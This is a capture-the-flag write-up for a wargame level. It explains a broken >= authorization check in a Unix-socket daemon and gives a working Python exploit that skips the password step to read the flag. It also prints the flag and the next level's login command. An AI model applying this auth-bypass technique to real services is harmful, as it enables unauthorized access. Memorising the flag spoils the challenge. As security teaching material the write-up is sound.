# level08 — broken authorization check in a Unix-socket daemon

## Flag
s5cAhoAfNT9GrgqykhZavyBg9

## TL;DR
`blacksun` is a daemon (running as flag08) speaking a small binary protocol over a
Unix socket. The ADMIN command is gated by a check that uses **`state >= AUTH`**
instead of `state == ADMIN`. The HELLO handshake already sets the state to AUTH,
so ADMIN is accepted **right after HELLO** — the password step is never needed.

## Recon — the protocol is in the source
```sh
id                                        # we are in group blacksun
ls -la /run/blacksun/blacksun.sock        # srw-rw---- flag08 blacksun (we can connect)
cat /opt/snowcrash/level08/blacksun.c     # the header struct + #defines ARE the spec
```
Protocol (from `blacksun.c`):
- 8-byte header: `version:3, state:2, cmd:3` packed in byte 0, then
  `length:u32` (little-endian), `checksum:u16` (little-endian), 1 padding byte.
- payload follows the header.
- states: `INIT(0) -> AUTH(1) -> ADMIN(2)`.
- commands:
  - `HELLO(0)` — needs state INIT + magic `0xDEAD` in payload → sets state **AUTH**.
  - `AUTH(1)`  — needs the 32-byte key in `/etc/blacksun/auth.key` (unreadable to
    us) → would set state ADMIN.
  - `ADMIN(2)` — reads `/home/flag08/.flag` and returns it.

## The vulnerability
The ADMIN handler calls `CHECK_STATE(STATE_ADMIN)`, but that macro tests
**`state >= STATE_AUTH`** rather than `state == STATE_ADMIN`. Since HELLO already
raises the state to AUTH (value 1) and `AUTH(1) >= AUTH(1)` is true, an ADMIN
request is accepted after only the HELLO handshake — **skipping the password**
check entirely. Classic "`>=` a lower privilege" authorization bug.

## Exploit
Connect, send HELLO (magic `0xDEAD`) to reach AUTH, then send ADMIN
(this is `pwn08.py` in this folder):
```python
import socket

def checksum(buf):
    acc = 0
    for i, b in enumerate(buf):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF

def header(version, state, cmd, length, csum):
    b0 = (version & 7) | ((state & 3) << 3) | ((cmd & 7) << 5)
    return bytes([b0]) + length.to_bytes(4, 'little') + csum.to_bytes(2, 'little') + b'\x00'

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect('/run/blacksun/blacksun.sock')

p = (0xDEAD).to_bytes(2, 'little')          # HELLO magic
s.sendall(header(1, 0, 0, len(p), checksum(p)) + p)
print(s.recv(1024))                         # HELLO OK -> state becomes AUTH

s.sendall(header(1, 0, 2, 0, 0))            # ADMIN, no payload (bug lets it through)
print(s.recv(1024))                         # ACCESS GRANTED\nFLAG=...
```
```sh
python3 pwn08.py
# -> FLAG=s5cAhoAfNT9GrgqykhZavyBg9
ssh level09@localhost -p 4242
```

## Why it works
We rebuild the exact wire format the daemon parses: pack `version/state/cmd` into
byte 0, little-endian `length`/`checksum`, and compute the same XOR-based checksum
the server validates. HELLO with magic `0xDEAD` is accepted and bumps the state to
AUTH. The ADMIN handler's `>=` check then passes at AUTH, so the server reads
`/home/flag08/.flag` (as flag08) and sends it back — we never possessed the
32-byte key.

## Likely defense questions
- **Where exactly is the bug?** The `CHECK_STATE` macro: `state >= STATE_AUTH`
  instead of `state == STATE_ADMIN` for the ADMIN gate.
- **Why send HELLO at all?** The ADMIN check requires state ≥ AUTH; INIT(0) is
  below AUTH(1). HELLO is the only command that raises the state without the
  secret key, so it's the minimum step to satisfy the (broken) check.
- **How did you get the header/checksum right?** `blacksun.c` defines the struct
  layout, the field bit-packing, and the checksum function; the exploit mirrors
  them exactly.
- **Could you reach ADMIN without the key normally?** No — correctly you'd need
  AUTH(1) with the 32-byte key to become ADMIN(2). The `>=` bug removes that
  requirement.

## Security lesson & fix
An authorization check must require the **exact** privilege level, not "≥" a lower
one. Using `state >= STATE_AUTH` for an ADMIN action let a merely-authenticated
(here, not even authenticated) client reach admin. **Fail closed** and compare the
precise required state (`state == STATE_ADMIN`).
